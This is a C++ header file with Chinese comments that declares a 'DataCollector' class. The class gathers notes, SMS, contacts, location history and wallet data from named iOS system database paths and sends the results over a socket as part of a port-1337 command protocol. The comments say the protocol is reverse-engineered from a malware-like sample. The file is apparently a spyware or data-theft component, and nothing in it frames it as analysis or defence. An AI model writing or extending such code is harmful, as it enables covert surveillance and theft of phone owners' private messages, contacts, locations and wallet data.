// DataCollector.h - 1337 端口协议命令补全：memo / sms / contacts / location / wallet
// 逆向自 libappcore.dylib 协议（PROTOCOL.md §1.3）与 gtgj 样本 libMediaCore 的路径清单
#pragma once
#include <string>
#include <vector>

namespace acquisition {

// 单条数据记录
struct DataRecord {
    std::string id;
    std::string timestamp;
    std::string payload;      // 已序列化内容
};

// 采集结果
struct CollectionResult {
    bool ok = false;
    std::string format;       // "xml" | "vcf" | "json"
    std::string content;
    size_t records = 0;
    std::string error;
};

class DataCollector {
public:
    // 备忘录: /var/mobile/Library/Notes/notes.sqlite → XML
    static CollectionResult CollectMemo(const char* dbPath = nullptr);
    // 短信: /var/mobile/Library/SMS/sms.db → XML
    static CollectionResult CollectSMS(const char* dbPath = nullptr);
    // 通讯录: /var/mobile/Library/AddressBook/AddressBook.sqlitedb → VCF
    static CollectionResult CollectContacts(const char* dbPath = nullptr);
    // 位置历史: /var/mobile/Library/Caches/locationd/ → JSON
    static CollectionResult CollectLocation(const char* cacheDir = nullptr);
    // 钱包: 已知钱包容器 → JSON
    static CollectionResult CollectWallet(const char* containerRoot = nullptr);

    // 把采集结果通过 socket fd 发送（协议输出）
    static bool SendOverFd(int fd, const CollectionResult& result);

    // XML/JSON 转义
    static std::string XmlEscape(const std::string& s);
    static std::string JsonEscape(const std::string& s);

    // 默认路径（macOS/iOS 上真实路径）
    static const char* DefaultMemoDB();
    static const char* DefaultSmsDB();
    static const char* DefaultAddressBookDB();
    static const char* DefaultLocationDir();
    static const char* DefaultContainerRoot();
};

} // namespace acquisition
